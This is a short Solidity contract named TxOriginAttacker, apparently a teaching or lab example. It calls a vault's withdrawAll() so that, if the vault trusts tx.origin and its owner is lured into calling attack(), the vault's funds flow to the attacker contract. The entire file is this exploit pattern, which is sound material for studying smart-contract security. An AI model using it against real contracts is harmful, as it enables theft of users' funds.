// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface ITxOriginVault {
    function withdrawAll() external;
}

contract TxOriginAttacker {
    ITxOriginVault public vault;

    constructor(ITxOriginVault _vault) {
        vault = _vault;
    }

    function attack() external {
        vault.withdrawAll();
    }

    receive() external payable {}
}
